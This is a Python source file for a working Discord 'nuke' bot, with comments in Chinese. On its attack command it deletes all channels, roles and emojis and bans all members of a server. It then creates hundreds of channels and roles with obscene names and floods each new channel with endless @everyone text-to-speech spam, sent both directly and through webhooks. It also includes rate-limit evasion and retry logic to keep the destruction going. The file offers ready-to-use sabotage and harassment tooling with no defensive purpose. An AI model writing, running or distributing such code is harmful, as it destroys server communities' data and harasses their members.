import asyncio

import aiohttp
import discord
from aiolimiter import AsyncLimiter
from discord.ext import commands

# == config ==
command_prefix = "!"
command_name = "attack"

channel_name = "吃我雞巴"
role_name = "吃我雞巴"
webhook_name = "幹垃圾群組"
spam_msg = "@everyone @here\n吃我雞巴"

webhook_max_attempts = 20

# ============

bot = commands.Bot(command_prefix=command_prefix, intents=discord.Intents.all(), help_command=None)
token = ""

# ---- 全域 48 req/s 排隊 ----
global_limiter = AsyncLimiter(max_rate=48, time_period=1)
_original_request = bot.http.request


async def rate_limited_request(*args, **kwargs):
    async with global_limiter:
        return await _original_request(*args, **kwargs)


bot.http.request = rate_limited_request
# ----------------------------


@bot.event
async def on_ready():
    print(f"您的炸群機器人 {bot.user} 已準備")
    print(f"請使用 {command_prefix}{command_name} 進行轟炸")


# ---- 刪除：先蒐集，再一次 gather ----

async def delete_channel(ctx):
    await asyncio.gather(
        *(c.delete() for c in list(ctx.guild.channels)),
        return_exceptions=True,
    )


async def delete_role(ctx):
    await asyncio.gather(
        *(r.delete() for r in ctx.guild.roles if not r.is_default()),
        return_exceptions=True,
    )


async def ban_member(ctx):
    await asyncio.gather(
        *(m.ban() for m in list(ctx.guild.members)),
        return_exceptions=True,
    )


async def delete_emoji(ctx):
    await asyncio.gather(
        *(e.delete() for e in list(ctx.guild.emojis)),
        return_exceptions=True,
    )


# ---- 建立 ----

async def create_channels(ctx):
    try:
        return await ctx.guild.create_text_channel(name=channel_name)
    except Exception as e:
        print(f"[建立頻道失敗] {e!r}")
        return None


async def create_roles(ctx):
    try:
        return await ctx.guild.create_role(name=role_name)
    except Exception as e:
        print(f"[建立身分組失敗] {e!r}")
        return None


async def extra(ctx):
    tasks = []
    for _ in range(500):
        tasks.append(asyncio.create_task(create_channels(ctx)))
        tasks.append(asyncio.create_task(create_roles(ctx)))
    await asyncio.gather(*tasks, return_exceptions=True)


@bot.command(name=command_name)
async def attack(ctx):
    await asyncio.gather(
        delete_channel(ctx),
        delete_role(ctx),
        ban_member(ctx),
        delete_emoji(ctx),
    )
    await asyncio.sleep(1)
    await extra(ctx)


# ---- webhook ----

async def create_webhook_with_retry(channel):
    attempts = 0

    while True:
        if channel.guild.get_channel(channel.id) is None:
            print(f"[跳過] {channel.name} 已被刪除")
            return None

        try:
            return await channel.create_webhook(name=webhook_name)

        except discord.RateLimited as e:
            print(f"[限流] {channel.name} 等 {e.retry_after:.2f}s")
            await asyncio.sleep(e.retry_after)

        except discord.Forbidden:
            print(f"[放棄] {channel.name} 沒有建立 webhook 的權限")
            return None

        except discord.NotFound:
            print(f"[跳過] {channel.name} 已消失")
            return None

        except discord.HTTPException as e:
            if e.status == 429:
                try:
                    wait = float(e.response.headers.get("Retry-After", 60))
                except Exception:
                    wait = 60.0
                print(f"[429] {channel.name} 等 {wait:.1f}s")
                await asyncio.sleep(wait)
                continue
            attempts += 1
            if attempts > webhook_max_attempts:
                print(f"[放棄] {channel.name} 重試 {attempts} 次仍失敗：{e!r}")
                return None
            print(f"[重試] {channel.name} {e!r}（第 {attempts} 次）")
            await asyncio.sleep(1)

        except (aiohttp.ClientError, asyncio.TimeoutError) as e:
            attempts += 1
            if attempts > webhook_max_attempts:
                print(f"[放棄] {channel.name} 重試 {attempts} 次仍失敗：{e!r}")
                return None
            print(f"[重試] {channel.name} {e!r}（第 {attempts} 次）")
            await asyncio.sleep(1)


# ---- 洗版 ----

async def spam(channel):
    holder = {"webhook": None, "acquiring": False}

    def start_acquire():
        if holder["acquiring"]:
            return
        holder["acquiring"] = True

        async def run():
            try:
                holder["webhook"] = await create_webhook_with_retry(channel)
            finally:
                holder["acquiring"] = False

        asyncio.create_task(run())

    start_acquire()

    while True:
        wh = holder["webhook"]
        sends = [channel.send(spam_msg, tts=True)]
        if wh is not None:
            sends.append(wh.send(spam_msg, tts=True))

        results = await asyncio.gather(*sends, return_exceptions=True)

        if isinstance(results[0], (discord.NotFound, discord.Forbidden)):
            print(f"[停止] {channel.name}：{results[0]!r}")
            break

        for r in results:
            if isinstance(r, discord.HTTPException) and r.status == 429:
                try:
                    wait = float(r.response.headers.get("Retry-After", 60))
                except Exception:
                    wait = 60.0
                print(f"[429] {channel.name} 等 {wait:.1f}s")
                await asyncio.sleep(wait)
                break

        if wh is not None and isinstance(results[1], discord.NotFound):
            print(f"[重抓] {channel.name} 的 webhook 被刪了")
            holder["webhook"] = None
            start_acquire()


@bot.event
async def on_guild_channel_create(channel):
    if not isinstance(channel, discord.TextChannel):
        return
    asyncio.create_task(spam(channel))


if __name__ == "__main__":
    bot.run(token)